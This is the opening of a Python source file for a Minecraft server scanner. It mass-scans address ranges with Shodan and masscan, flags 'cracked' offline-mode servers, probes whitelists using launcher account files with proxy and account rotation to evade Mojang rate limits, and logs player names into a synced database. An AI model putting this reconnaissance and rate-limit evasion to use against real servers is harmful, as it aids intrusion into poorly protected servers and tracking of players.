#!/usr/bin/env python3
# === Minecraft Scanner by Cev-API ===

try:
    import shodan
except ImportError:
    # Optional dependency: everything except Shodan search works without it.
    shodan = None
import codecs
import bisect
import gzip
try:
    from compression import zstd as _zstd   # Python 3.14+
except ImportError:
    _zstd = None
import socket
import struct
import json
import re
import os
import queue
import random
import sys
import time
import shutil
import subprocess
import tempfile
import ipaddress
import urllib.request
import urllib.error
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed, wait, FIRST_COMPLETED
try:
    import nbtlib
    from nbtlib import Compound, String, Byte
    _NBTLIB_AVAILABLE = True
except ImportError:
    # Optional dependency: only needed for Export to servers.dat.
    nbtlib = None
    Compound = String = Byte = None
    _NBTLIB_AVAILABLE = False


def _require_nbtlib():
    if not _NBTLIB_AVAILABLE:
        raise RuntimeError("nbtlib is not installed (pip install nbtlib) — Export to servers.dat is unavailable")

# Qt (PySide6) UI + threading
import threading
_QT_AVAILABLE = True
try:
    from PySide6.QtCore import Qt, QTimer, QThread, QBuffer, QByteArray
    from PySide6.QtGui import QIcon, QPixmap, QImage, QColor, QImageReader
    from PySide6.QtWidgets import (
        QApplication, QCheckBox, QComboBox, QDialog, QFileDialog, QGridLayout,
        QHBoxLayout, QHeaderView, QInputDialog, QLabel, QLineEdit, QMainWindow,
        QMessageBox, QPlainTextEdit, QProgressBar, QPushButton, QRadioButton, QSplitter,
        QSpinBox, QTabWidget, QTableWidget, QTableWidgetItem, QVBoxLayout, QWidget,
    )
except ImportError:
    # Headless fallback: the scanning/DB/sync core below must stay usable
    # without Qt (headless servers, CLI). GUI classes still *define*
    # against these inert stand-ins but must never be instantiated
    # headless; CLI paths never touch them.
    _QT_AVAILABLE = False
    import types as _stub_types
    from unittest import mock as _stub_mock

    def _make_qt_stub_module(_name):
        _mod = _stub_types.ModuleType(_name)

        def __getattr__(_attr, _mod=_mod, _name=_name):
            _cls = type(_attr, (_stub_mock.MagicMock,), {})
            _cls.__module__ = _name
            setattr(_mod, _attr, _cls)
            return _cls

        _mod.__getattr__ = __getattr__
        sys.modules[_name] = _mod
        return _mod

    for _m in ("PySide6", "PySide6.QtCore", "PySide6.QtGui",
               "PySide6.QtWidgets"):
        _make_qt_stub_module(_m)
    del _make_qt_stub_module
    from PySide6.QtCore import Qt, QTimer, QThread, QBuffer, QByteArray
    from PySide6.QtGui import QIcon, QPixmap, QImage, QColor, QImageReader
    from PySide6.QtWidgets import (
        QApplication, QCheckBox, QComboBox, QDialog, QFileDialog, QGridLayout,
        QHBoxLayout, QHeaderView, QInputDialog, QLabel, QLineEdit, QMainWindow,
        QMessageBox, QPlainTextEdit, QProgressBar, QPushButton, QRadioButton, QSplitter,
        QSpinBox, QTabWidget, QTableWidget, QTableWidgetItem, QVBoxLayout, QWidget,
    )
try:
    from qt_helpers import (
        QtBaseMixin, ResultTable, make_table_sortable, q_ask_open, q_ask_save,
        q_ask_string, q_error, q_info, ask_reason_with_whitelist,
        ensure_shodan_key_ui as _qt_ensure_shodan_key_ui,
        SudoPasswordDialog, ui_after,
    )
except ImportError:
    # Same headless deal for the Qt helper module (it imports PySide6
    # itself, so it is missing exactly when Qt is). A working PySide6
    # install is left alone; only the helper names are stubbed.
    _QT_AVAILABLE = False
    import types as _stub_types
    from unittest import mock as _stub_mock
    _qh = _stub_types.ModuleType("qt_helpers")
    for _n in ("QtBaseMixin", "ResultTable", "make_table_sortable",
               "q_ask_open", "q_ask_save", "q_ask_string", "q_error",
               "q_info", "ask_reason_with_whitelist",
               "ensure_shodan_key_ui", "SudoPasswordDialog", "ui_after"):
        setattr(_qh, _n, type(_n, (_stub_mock.MagicMock,),
                             {"__module__": "qt_helpers"}))
    sys.modules["qt_helpers"] = _qh
    from qt_helpers import (
        QtBaseMixin, ResultTable, make_table_sortable, q_ask_open, q_ask_save,
        q_ask_string, q_error, q_info, ask_reason_with_whitelist,
        ensure_shodan_key_ui as _qt_ensure_shodan_key_ui,
        SudoPasswordDialog, ui_after,
    )
    del _qh

import base64  
import io      
import hmac
import secrets

import db_format
try:
    from PIL import Image
    _PIL_AVAILABLE = True
except Exception:
    _PIL_AVAILABLE = False
import hashlib
import uuid
import zlib
_CRYPTO_BACKEND = None
try:
    from cryptography.hazmat.primitives.asymmetric import padding as rsa_padding
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives.serialization import load_der_public_key
    from cryptography.hazmat.backends import default_backend
    try:
        # cryptography >= ~44: CFB8 lives here; the old location emits a
        # CryptographyDeprecationWarning (and will be removed in 49.0.0).
        from cryptography.hazmat.decrepit.ciphers.modes import CFB8 as _CFB8
    except ImportError:
        _CFB8 = None

    def _cfb8(iv):
        if _CFB8 is not None:
            return _CFB8(iv)
        return modes.CFB8(iv)

    _CRYPTO_BACKEND = "cryptography"
except Exception:
    # PyPy does not get a working cryptography wheel on every release
    # (PyO3/PyPy ABI mismatches). PyCryptodome ships a PyPy wheel and
    # provides the same RSA PKCS#1 v1.5 and AES-CFB8 pieces used here.
    try:
        from Crypto.Cipher import AES as _PyAES
        from Crypto.Cipher import PKCS1_v1_5 as _PyPKCS1
        from Crypto.PublicKey import RSA as _PyRSA
        _CRYPTO_BACKEND = "pycryptodome"
    except Exception:
        _CRYPTO_BACKEND = None
_CRYPTO_AVAILABLE = _CRYPTO_BACKEND is not None


class _UpdateWrapper:
    """Expose PyCryptodome's encrypt/decrypt as .update(), like cryptography."""
    def __init__(self, fn):
        self._fn = fn

    def update(self, data):
        return self._fn(data)


def _make_cfb8_pair(key, iv):
    """(encryptor, decryptor) for AES-CFB8 with either crypto backend."""
    if _CRYPTO_BACKEND == "cryptography":
        decryptor = Cipher(
            algorithms.AES(key), _cfb8(iv), backend=default_backend()
        ).decryptor()
        encryptor = Cipher(
            algorithms.AES(key), _cfb8(iv), backend=default_backend()
        ).encryptor()
        return encryptor, decryptor
    if _CRYPTO_BACKEND == "pycryptodome":
        enc = _PyAES.new(key, _PyAES.MODE_CFB, iv=iv, segment_size=8)
        dec = _PyAES.new(key, _PyAES.MODE_CFB, iv=iv, segment_size=8)
        return _UpdateWrapper(enc.encrypt), _UpdateWrapper(dec.decrypt)
    raise RuntimeError("cryptography or pycryptodome is required")


def _load_rsa_public_key(der):
    if _CRYPTO_BACKEND == "cryptography":
        return load_der_public_key(der, backend=default_backend())
    if _CRYPTO_BACKEND == "pycryptodome":
        return _PyRSA.import_key(der)
    raise RuntimeError("cryptography or pycryptodome is required")


def _rsa_encrypt(public_key, data):
    if _CRYPTO_BACKEND == "cryptography":
        return public_key.encrypt(data, rsa_padding.PKCS1v15())
    if _CRYPTO_BACKEND == "pycryptodome":
        return _PyPKCS1.new(public_key).encrypt(data)
    raise RuntimeError("cryptography or pycryptodome is required")

SHODAN_KEY_PATH = os.path.join(os.getcwd(), "shodan_key.txt")
SERVERS_DB_FILE = "servers.db"
NOTES_DB_FILE = "notes.db"
MAX_NOTE_CHARS = 4000
MAX_NOTES_PER_SYNC = 2000
TIMEOUT = 3
PROTOCOL_VERSION = 772
MAX_WORKERS = 100
# Status rescans are I/O bound; a larger pool keeps more handshakes in
# flight. Database and user-log writes are batched in scan_servers_gui().
try:
    STATUS_WORKERS = max(1, int(os.environ.get("MC_STATUS_WORKERS", "256")))
except Exception:
    STATUS_WORKERS = 256
try:
    STATUS_TIMEOUT = max(
        0.2, float(os.environ.get("MC_STATUS_TIMEOUT", str(TIMEOUT))))
except Exception:
    STATUS_TIMEOUT = TIMEOUT
USER_LOG_REFRESH_INTERVAL = 2.0
SERVERS_DAT_PATH = os.path.expandvars(r"%APPDATA%\.minecraft\servers.dat")
BACKUP_PATH = SERVERS_DAT_PATH + ".bak"

IGNORE_FILE = "ignore.txt"
EXCLUDE_FILE = "exclude.conf"
SAVED_FILE = "saved.txt"
DEFAULT_JSONL_FILE = "minecraft_servers.json"
USER_LOG_FILE = "user_log.json"
SERVER_MONITOR_FILE = "server_monitor_log.json"
DEFAULT_MONITOR_INTERVAL = 60
CRACKED_LOG_FILE = "cracked_scan.log"
WHITELIST_LOG_FILE = "whitelist_scan.log"
CRACKED_VERIFY_WORKERS = 50
MC_ACCOUNTS_FILE = "mc_accounts.json"


def _default_prism_accounts_paths():
    if os.name == "nt":
        base = os.environ.get("APPDATA", "")
        if base:
            return [os.path.join(base, "PrismLauncher", "accounts.json")]
        return ["PrismLauncher/accounts.json"]
    if sys.platform == "darwin":
        return [os.path.expanduser(
            "~/Library/Application Support/PrismLauncher/accounts.json")]
    base = os.environ.get("XDG_DATA_HOME") or os.path.expanduser("~/.local/share")
    native = os.path.join(base, "PrismLauncher", "accounts.json")
    flatpak = os.path.expanduser(
        "~/.var/app/org.prismlauncher.PrismLauncher/data/"
        "PrismLauncher/accounts.json")
    return [native, flatpak]


PRISM_ACCOUNTS_PATHS = _default_prism_accounts_paths()
PRISM_ACCOUNTS_PATH = PRISM_ACCOUNTS_PATHS[0]
PROXIES_FILE = "proxies.json"
PROXY_TEST_HOST = "api.minecraftservices.com"
PROXY_TEST_PORT = 443
# Cracked (offline-mode) whitelist probes run in parallel with no throttle and
# never touch Mojang auth. Online-mode probes reserve Mojang contact slots:
# one per account every 10s, and one globally every 5s (Mojang rate-limits by
# IP as well as account).
WHITELIST_VERIFY_WORKERS = 20
MOJANG_ACCOUNT_PROBE_COOLDOWN = 20.0
MOJANG_GLOBAL_PROBE_COOLDOWN = 10.0
WHITELIST_ACCOUNT_COOLDOWN = 120
WHITELIST_ACCOUNT_COOLDOWN_ESCALATED = 600
MOJANG_RATE_LIMIT_COOLDOWN = 45
MOJANG_JOIN_RETRIES = 2
NETWORK_SCAN_WORKERS = 500
NETWORK_SCAN_DEFAULT_PORTS = "25565"
NETWORK_SCAN_MAX_HOSTS = 4096
# --- masscan backend (fast SYN port discovery before Minecraft handshake) ---
MASSCAN_BIN = shutil.which("masscan") or "masscan"
MASSCAN_DEFAULT_RATE = 10000
MASSCAN_DEFAULT_WAIT = 2
MASSCAN_MAX_HOSTS = 1000000
MASSCAN_OUTPUT_TIMEOUT_MARGIN = 30

# Never trust a server-provided length.  Apart from protecting against broken
# servers, this prevents a single scan target from reserving gigabytes of RAM.
MAX_STATUS_RESPONSE_BYTES = 4 * 1024 * 1024
MAX_FAVICON_RESPONSE_BYTES = 512 * 1024
MAX_PROXY_HEADER_BYTES = 64 * 1024
MAX_ICON_CACHE_ENTRIES = 512
# Minecraft VarInts are signed 32-bit on the wire. Keeping this bound also
# stops a crafted status response ("protocol": -1) from making varint_encode
# spin forever (negative numbers never reach zero when shifted right).
MAX_VARINT_VALUE = 0x7FFFFFFF

_WHITELIST_LOG_LOCK = threading.Lock()
_SERVER_DB_LOCK = threading.Lock()
HISTORY_PRUNE_INTERVAL = 3600
_LAST_HISTORY_PRUNE = 0.0
_HISTORY_PRUNE_LOCK = threading.Lock()


def prune_old_history(force=False):
    """Thin activity history by age (hourly by default).

    Older sightings are thinned and averaged, never deleted by age.  Each
    server's first and newest sighting are kept so first/last-seen dates
    survive.  Seen names live on server_state.players_ever and are
    unaffected.
    """
    global _LAST_HISTORY_PRUNE
    now = time.time()
    if not force and now - _LAST_HISTORY_PRUNE < HISTORY_PRUNE_INTERVAL:
        return 0
    with _HISTORY_PRUNE_LOCK:
        now = time.time()
        if not force and now - _LAST_HISTORY_PRUNE < HISTORY_PRUNE_INTERVAL:
            return 0
        with _SERVER_DB_LOCK:
            con = _server_db_connect()
            try:
                stats = db_format.prune_activity(con)
                con.commit()
                removed = int(stats.get("thinned", 0))
            finally:
                con.close()
        _LAST_HISTORY_PRUNE = time.time()
        return removed
_NOTES_DB_LOCK = threading.Lock()
_SERVER_DB_INITIALIZED = set()
# Local-only coverage record for block-level sweeps (/20 fallback and slash16).
# It is deliberately not part of the shared schema or sync payload.
SERVER_RESCAN_SCHEMA = (
    "CREATE TABLE IF NOT EXISTS server_rescan ("
    " ip_port TEXT PRIMARY KEY,"
    " last_rescanned INTEGER NOT NULL DEFAULT 0"
    ") WITHOUT ROWID"
)
BOGON_CLEANUP_KEY = "bogon_cleanup_v1"
MAINTENANCE_INTERVAL = 6 * 3600
MAINTENANCE_META_KEY = "sync_maintenance_at"

# Cooperative shutdown. Ctrl+C / SIGTERM / window close sets this so that
# (a) probes bail between steps instead of finishing every queued target,
# and (b) executors stop waiting for queued futures. Without it a Ctrl+C
# during a big sweep waits for the whole queue, then the interpreter's
# atexit hook joins those same threads again ("Exception ignored on
# threading shutdown" / apparent hang).
_SHUTDOWN = threading.Event()


def request_shutdown():
    """Ask all scans and probes to stop as soon as convenient."""
    try:
        _SHUTDOWN.set()
    except Exception:
        pass


def shutdown_requested():
    """True once request_shutdown() has been called."""
    try:
        return _SHUTDOWN.is_set()
    except Exception:
        return False


_SERVER_DB_TAB_INSTANCE = None
# Throttle for online-mode (Mojang-authenticated) whitelist probes only.
# Cracked/offline probes never touch this. The lock spaces the *start* of
# Mojang contacts: per account and globally by IP.
_WHITELIST_ONLINE_THROTTLE_LOCK = threading.Lock()
_MOJANG_ACCOUNT_NEXT = {}
_MOJANG_GLOBAL_NEXT = [0.0]
# Remembers each server's protocol number from earlier status pings so the
# whitelist check can open its single login connection straight away instead
# of doing a status ping first (Paper kicks rapid reconnects with
# "Connection throttled").
_PROTOCOL_CACHE = {}
_PROTOCOL_CACHE_LOCK = threading.Lock()
_OFFLINE_UUID_CACHE = {}
_OFFLINE_UUID_CACHE_LOCK = threading.Lock()
MAX_OFFLINE_UUID_CACHE = 50000

def sanitize_protocol(value, default=None):
    """Return a usable protocol number, or ``default``.

    A server controls this value in its status JSON and it is copied into the
    DB/cache; it must never be negative or outside the VarInt range before it
    is fed to varint_encode().
    """
    try:
        protocol = int(value)
    except Exception:
        return default
    if protocol < 0 or protocol > MAX_VARINT_VALUE:
        return default
    return protocol

def _remember_protocol(ip_port, protocol):
    protocol = sanitize_protocol(protocol)
    if protocol is None:
        return
    try:
        with _PROTOCOL_CACHE_LOCK:
            _PROTOCOL_CACHE[ip_port] = protocol
    except Exception:
        pass

def _cached_protocol(ip_port):
    try:
        with _PROTOCOL_CACHE_LOCK:
            return sanitize_protocol(_PROTOCOL_CACHE.get(ip_port))
    except Exception:
        return None


def _stored_protocol(ip_port):
    """Last-seen protocol for this server from servers.db, or None.

    Lets a whitelist probe start with the right protocol after a restart,
    instead of spending an extra status connection to discover it (which
    Paper-style connection throttles treat as a rapid reconnect).
    """
    try:
        with _SERVER_DB_LOCK:
            con = _server_db_connect()
            try:
                cur = con.execute(
                    "SELECT protocol FROM servers WHERE ip_port=?",
                    (ip_port,))
                row = cur.fetchone()
            finally:
                try:
                    con.close()
                except Exception:
                    pass
        if not row or row[0] is None:
            return None
        return sanitize_protocol(row[0])
    except Exception:
        return None


def _persist_protocol(ip_port, protocol):
    """Store a protocol discovered by a probe, so future probes skip the
    status connection. Only updates existing rows (never creates one)."""
    protocol = sanitize_protocol(protocol)
    if protocol is None:
        return
    try:
        with _SERVER_DB_LOCK:
            con = _server_db_connect()
            try:
                cur = con.execute(
                    "SELECT protocol FROM servers WHERE ip_port=?",
                    (ip_port,))
                row = cur.fetchone()
                if not row:
                    return
                try:
                    old = int(row[0]) if row[0] is not None else None
                except Exception:
                    old = None
                if old == protocol:
                    return
                con.execute(
                    "UPDATE server_state SET protocol=?, needs_sync=1"
                    " WHERE ip_port=?", (protocol, ip_port))
                con.commit()
            finally:
                try:
                    con.close()
                except Exception:
                    pass
    except Exception:
        pass
# When True, every whitelist verification (in all scan tabs) routes through
# proxies and rotates across all accounts to avoid rate limiting.
_WHITELIST_USE_PROXIES = False

def set_whitelist_proxy_mode(enabled):
    global _WHITELIST_USE_PROXIES
    _WHITELIST_USE_PROXIES = bool(enabled)

def whitelist_proxy_mode():
    return _WHITELIST_USE_PROXIES

class MinecraftSessionError(Exception):
    pass

def record_cracked_server(ip_port, message=""):
    """Record a definitive cracked verdict in servers.db and the cracked log."""
    message = sanitize_motd(message or "")[:500]
    try:
        ts = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
        line = f"{ts} | {ip_port} | {display_text(message, 500) or 'CRACKED'}\n"
        with open(CRACKED_LOG_FILE, "a", encoding="utf-8") as f:
            f.write(line)
    except Exception:
        pass
    try:
        update_server_cracked(ip_port, "Yes", message or "")
    except Exception:
        pass


# ==================== SERVER HISTORY DB (sqlite) ====================
# Canonical store of every server ever seen via a successful status ping.
# All scan paths funnel through ping_server(), which records here, so no
# manual "add" step is needed. first_seen is set once; last_seen, the
# latest MOTD/players/version and times_seen update on every re-sight.

_SQL_IDENT_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*$")


def _safe_sql_ident(name):
    """Identifier for DDL interpolation: bare [A-Za-z0-9_] only.

    SQLite cannot parameterize table/column names, so anything that ends up
    in PRAGMA/ALTER must be whitelisted rather than escaped.
    """
    text = str(name or "")
    if not _SQL_IDENT_RE.match(text):
        raise ValueError(f"unsafe SQL identifier: {name!r}")
    return text


def _add_column_if_missing(con, table, column, ddl):
    """Add a column to an existing local DB without recreating it.

    Migrations only: table/column are validated identifiers and the type
    declaration is restricted to a conservative character set, because DDL
    cannot use bound parameters. No user-controlled text may reach this.
    """
    try:
        table = _safe_sql_ident(table)
        column = _safe_sql_ident(column)
        ddl = str(ddl or "")
        if not re.fullmatch(r"[A-Za-z0-9_ ()\[\]'.,+-]+", ddl):
            return False
        existing = {row[1] for row in con.execute(f"PRAGMA table_info({table})")}
        if column not in existing:
            con.execute(f"ALTER TABLE {table} ADD COLUMN {column} {ddl}")
            return True
    except Exception:
        pass
    return False


# Player-name tracking: every server keeps two lists, stored as JSON arrays.
# players_now  = names in the latest status-ping player sample (currently online).
# players_ever = union of every name ever seen in a sample (stays after logout).
PLAYERS_EVER_MAX = 500  # cap per server; samples only hold ~12 names per sighting
PLAYER_NAME_MAX_LEN = 32  # Minecraft names are <= 16 chars; allow extra headroom
# Server-reported text is attacker-controlled: a hostile "Minecraft server"
# can return megabytes of MOTD/version/sample inside the 4 MB status cap.
# Stored fields are clamped to what the shared DB already accepts, so one
# such server cannot bloat servers.db or the sync upload.
MAX_MOTD_CHARS = 500
MAX_VERSION_CHARS = 100
MAX_SOURCE_CHARS = 64
MAX_COUNTED_PLAYERS = 1_000_000
MAX_SAMPLE_NAMES = 100       # per sighting (vanilla samples ~12)
MAX_USER_LOG_ENTRIES = 50000 # players shown/tracked in the User Log tab
MAX_SANITIZE_INPUT = 4000    # bound the regex work on hostile strings
MAX_COMPONENT_DEPTH = 32     # bound recursive chat-component flattening
MAX_COMPONENT_NODES = 4096   # bound total components walked per MOTD


def _clean_player_name(name):
    """One server-reported name -> stored string, or "" to drop.

    Names containing Minecraft color codes, emoji, control characters or
    other symbol-only junk are server-injected ad text, not real players.
    "Anonymous Player" is preserved here; callers that record activity
    filter it separately.
    """
    try:
        cleaned = "" if name is None else str(name)
    except Exception:
        return ""
    cleaned = cleaned[:PLAYER_NAME_MAX_LEN]
    if cleaned and db_format.is_spoofed_player_name(cleaned):
        return ""
    return cleaned


def _sample_names(sample):
    """Status-ping sample -> sorted unique names.

    Accepts ping_server's [(uuid, name)] tuples or plain name strings.
    Sorted for deterministic storage/merging; never raises.
    """
    try:
        names = []
        for item in sample or []:
            try:
                if isinstance(item, (list, tuple)):
                    raw = item[1] if len(item) > 1 else ""
                else:
                    raw = item
                cleaned = _clean_player_name(raw)
                if cleaned:
                    names.append(cleaned)
            except Exception:
                continue
        return sorted(set(names), key=str.lower)[:MAX_SAMPLE_NAMES]
    except Exception:
        return []


def _decode_player_list(value):
    """Stored JSON (or raw list) -> sorted unique names. Never raises."""
    try:
        if isinstance(value, str):
            parsed = json.loads(value) if value.strip() else []
        else:
            parsed = value
        if not isinstance(parsed, list):
            return []
        names = [_clean_player_name(n) for n in parsed]
        return sorted({n for n in names if n}, key=str.lower)
    except Exception:
        return []


def _encode_player_list(names):
    try:
        names = sorted({n for n in (names or []) if n}, key=str.lower)
        return json.dumps(names, ensure_ascii=False) if names else None
    except Exception:
        return None


def _merge_player_lists(old, new):
    """Union of two name lists, capped. Never raises.

    Established (old) names always win: newcomers only fill remaining
    slots, so a flood of junk names can never evict names already known.
    """
    try:
        old_list = _decode_player_list(old)
        new_list = _decode_player_list(new)
        seen = set(old_list)
        merged = list(old_list)
        for name in sorted(set(new_list) - seen, key=str.lower):
            if len(merged) >= PLAYERS_EVER_MAX:
                break
            merged.append(name)
        return merged
    except Exception:
        return []


def _server_db_connect():
    import sqlite3
    con = sqlite3.connect(SERVERS_DB_FILE, timeout=10)
    con.execute("PRAGMA journal_mode=WAL")
    con.execute("PRAGMA synchronous=NORMAL")
    return con


def _init_history_schema(con, backfill=False):
    """Create the per-sighting tables used by the viewer graphs."""
    db_format.init_history_schema(con)


def init_server_db():
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            # Creates or validates the current base table and servers view.
            db_format.ensure_format(con)
            added = _add_column_if_missing(con, "server_state", "needs_sync",
                                          "INTEGER DEFAULT 1")
            added |= _add_column_if_missing(con, "server_state", "players_now",
                                            "TEXT DEFAULT '[]'")
            added |= _add_column_if_missing(con, "server_state", "players_ever",
                                            "TEXT DEFAULT '[]'")
            _init_history_schema(con)
            con.execute(SERVER_RESCAN_SCHEMA)
            db_format.ensure_view(con, recreate=added)
            con.execute("CREATE INDEX IF NOT EXISTS idx_server_state_version"
                        " ON server_state(version)")
            con.commit()
            _SERVER_DB_INITIALIZED.add(os.path.abspath(SERVERS_DB_FILE))
            # One-time cleanup: bogons (loopback/LAN test servers) are no
            # longer persisted, so drop any rows from before this rule
            # (the sync-import filter keeps them from coming back).  This
            # walks every server row, so remember that it is done instead
            # of repeating it on each startup (a Pi 4 spent ~10s here).
            try:
                con.execute(
                    "CREATE TABLE IF NOT EXISTS db_meta ("
                    " key TEXT PRIMARY KEY, value TEXT)")
                done = con.execute(
                    "SELECT 1 FROM db_meta WHERE key=? LIMIT 1",
                    (BOGON_CLEANUP_KEY,)).fetchone()
                if not done:
                    # Cheap SQL prefilter first: a full Python pass over
                    # ~250k rows costs ~10s on a Pi 4.  This selects only
                    # addresses in a bogon-looking range (with a few broad
                    # prefixes such as 172.*); the exact check below handles
                    # the handful of matches.
                    cur = con.execute(
                        "SELECT ip_port FROM server_state WHERE"
                        " ip_port LIKE '0.%' OR ip_port LIKE '10.%'"
                        " OR ip_port LIKE '127.%'"
                        " OR ip_port LIKE '169.254.%'"
                        " OR ip_port LIKE '172.%'"
                        " OR ip_port LIKE '192.0.0.%'"
                        " OR ip_port LIKE '192.0.2.%'"
                        " OR ip_port LIKE '192.88.99.%'"
                        " OR ip_port LIKE '192.168.%'"
                        " OR ip_port LIKE '198.18.%'"
                        " OR ip_port LIKE '198.19.%'"
                        " OR ip_port LIKE '198.51.100.%'"
                        " OR ip_port LIKE '203.0.113.%'"
                        " OR CAST(substr(ip_port, 1,"
                        "      instr(ip_port, '.') - 1) AS INTEGER) >= 224")
                    drop = []
                    for (ip_port,) in cur:
                        try:
                            if _is_bogon_ip(get_ip_only(ip_port or "")):
                                drop.append((ip_port,))
                        except Exception:
                            continue
                    if drop:
                        con.executemany(
                            "DELETE FROM server_state WHERE ip_port=?", drop)
                        con.executemany(
                            "DELETE FROM server_history WHERE server_id IN"
                            " (SELECT server_id FROM server_ids"
                            "  WHERE ip_port=?)", drop)
                        con.executemany(
                            "DELETE FROM server_history_unsynced"
                            " WHERE server_id IN (SELECT server_id"
                            "  FROM server_ids WHERE ip_port=?)", drop)
                        con.executemany(
                            "DELETE FROM server_first_seen WHERE server_id IN"
                            " (SELECT server_id FROM server_ids"
                            "  WHERE ip_port=?)", drop)
                        con.executemany(
                            "DELETE FROM server_ids WHERE ip_port=?", drop)
                        con.executemany(
                            "DELETE FROM server_rescan WHERE ip_port=?", drop)
                    con.execute(
                        "INSERT OR REPLACE INTO db_meta (key, value)"
                        " VALUES (?, '1')", (BOGON_CLEANUP_KEY,))
                    con.commit()
            except Exception:
                pass
            try:
                con.execute(
                    "DELETE FROM server_rescan WHERE ip_port NOT IN"
                    " (SELECT ip_port FROM server_state)")
                con.commit()
            except Exception:
                pass
        finally:
            con.close()


def _record_server_result_locked(con, result, source, now):
    """Apply one result using an already-open connection and DB lock.

    Shared by the single-result and batched paths.  Returns True when a row
    was written.
    """
    if not isinstance(result, dict) or not result.get("ip"):
        return False
    ip_port = strict_ip_port(result.get("ip"))
    if not ip_port:
        return False
    try:
        host, port = split_host_port(ip_port)
    except Exception:
        host, port = ip_port, 25565
    # Bogons (loopback, private LAN, ...) are never persisted: they are
    # meaningless to anyone else (and the DB syncs to the shared network
    # DB). Scanning/displaying them still works; only storage skips.
    try:
        if _is_bogon_ip(host):
            return False
    except Exception:
        pass
    motd = sanitize_motd(result.get("motd", ""))[:MAX_MOTD_CHARS]
    try:
        online = max(0, min(int(result.get("players", 0)),
                            MAX_COUNTED_PLAYERS))
    except Exception:
        online = 0
    try:
        maximum = max(0, min(int(result.get("max_players", 0)),
                             MAX_COUNTED_PLAYERS))
    except Exception:
        maximum = 0
    version = sanitize_motd(result.get("version", "") or "")[
        :MAX_VERSION_CHARS]
    try:
        source = str(source or "")[:MAX_SOURCE_CHARS] or "scan"
    except Exception:
        source = "scan"
    protocol = sanitize_protocol(result.get("protocol"))
    if db_format.is_placeholder_server(motd, version, maximum):
        return False

    # Port mirrors: the same host answering with the same MOTD/version/
    # protocol on several ports.  The batch dedupe pass uses this exact
    # signature too.  A *new* mirror port is not inserted; it is redirected
    # to the existing representative.  A row that is already in the DB is
    # still refreshed normally, otherwise rescanning a legacy duplicate
    # would leave its last_seen stale forever.
    signature = db_format.dedupe_signature(motd, version, protocol)
    canonical = None
    # An empty MOTD/version is not enough identity to call another port a
    # mirror; leave those for the batch dedupe pass.
    if signature[0] or signature[1]:
        try:
            canonical = con.execute(
                "SELECT ip_port FROM server_state"
                " WHERE ip_port >= ? AND ip_port < ?"
                " AND lower(trim(COALESCE(motd, ''))) = ?"
                " AND lower(trim(COALESCE(version, ''))) = ?"
                " AND COALESCE(CAST(protocol AS INTEGER), -1) = ?"
                " ORDER BY ip_port LIMIT 1",
                (host + ":", host + ";", signature[0], signature[1],
                 signature[2]),
            ).fetchone()
        except Exception:
            canonical = None
    if canonical and canonical[0] != ip_port:
        existing = None
        try:
            existing = con.execute(
                "SELECT 1 FROM server_state WHERE ip_port=?",
                (ip_port,)).fetchone()
        except Exception:
            existing = None
        if existing is None:
            try:
                result["duplicate"] = True
                result["duplicate_of"] = canonical[0]
            except Exception:
                pass
            # Refresh the existing representative instead of adding the
            # mirror.  New mirrors are hidden from strategy scoring.
            redirected = strict_ip_port(canonical[0])
            if redirected:
                ip_port = redirected
                try:
                    host, port = split_host_port(ip_port)
                except Exception:
                    pass

    # Only an authoritative cracked/whitelist probe may persist a verdict.
    if db_format.source_is_cracked_verdict(source):
        cracked = 1 if result.get("cracked") else None
    else:
        cracked = None
    # Player-name lists: the live sample is the current roster; the union of
    # every sample ever seen stays after logout. Minescan hits carry no
    # sample (webscan doesn't report one), so they must not blank the list
    # a previous full ping established — only full pings refresh it.
    sample_names = _sample_names(result.get("players_sample"))
    # "Anonymous Player" belongs in the server's player list, but it is not
    # a real account and must not enter the activity history.
    activity_names = [
        name for name in sample_names
        if not db_format.is_anonymous_player_name(name)]
    has_sample = source != "minescan"
    cur = con.execute(
        "SELECT times_seen, cracked, whitelist, last_source,"
        " players_now, players_ever, motd, online FROM server_state"
        " WHERE ip_port=?", (ip_port,))
    row = cur.fetchone()
    reset_first_seen = False
    if row is None:
        con.execute(
            "INSERT INTO server_state (ip_port, host, port, motd,"
            " players_online, max_players, version, protocol, cracked,"
            " needs_sync, times_seen, last_source, players_now,"
            " players_ever, online)"
            " VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, 1, 1, ?, ?, ?, 1)",
            (ip_port, None, port, motd, online, maximum, version,
             protocol, cracked, source,
             _encode_player_list(sample_names if has_sample else []),
             _encode_player_list(sample_names)),
        )
    else:
        (times_seen, old_cracked, old_whitelist,
         old_source, old_now, old_ever, old_motd, old_online) = row
        try:
            times_seen = int(times_seen or 0) + 1
        except Exception:
            times_seen = 1
        try:
            old_online = (1 if old_online is None
                          else (0 if int(old_online) == 0 else 1))
        except Exception:
            old_online = 1
        # A failed scan marks a server offline but keeps its last MOTD.
        # If it returns with a different MOTD, treat it as newly discovered;
        # a plain MOTD edit on an already-online server does not reset it.
        reset_first_seen = (old_online == 0 and bool(motd)
                            and str(old_motd or "") != motd)
        # Authoritative verdicts (the explicit cracked checker / whitelist
        # probe) are never overwritten by a plain status ping.  A verdict
        # that came from an earlier status sample is only a hint, so let the
        # newest sample refresh or clear it instead of keeping it forever.
        keep_cracked = old_cracked
        if db_format.source_is_cracked_verdict(old_source):
            if not db_format.source_is_cracked_verdict(source):
                source = old_source
        else:
            keep_cracked = cracked
        now_json = (_encode_player_list(sample_names) if has_sample
                    else old_now)
        ever_json = _encode_player_list(
            _merge_player_lists(old_ever, sample_names))
        con.execute(
            "UPDATE server_state SET host=?, port=?, motd=?,"
            " players_online=?, max_players=?, version=?,"
            " protocol=COALESCE(?, protocol), cracked=?, needs_sync=1,"
            " times_seen=?, last_source=?, players_now=?, players_ever=?,"
            " online=1 WHERE ip_port=?",
            (None, port, motd, online, maximum, version, protocol,
             keep_cracked, times_seen, source, now_json, ever_json,
             ip_port),
        )
    db_format.insert_history(
        con, ip_port, now, online, maximum, activity_names)
    if reset_first_seen:
        db_format.set_first_seen(con, ip_port, now, replace=True)
    else:
        db_format.ensure_first_seen(con, ip_port, now)
    return True


def record_server_result(result, source="scan"):
    """Upsert one successful ping_server() result into the history DB."""
    _ensure_server_db()
    now = time.time()
    changed = False
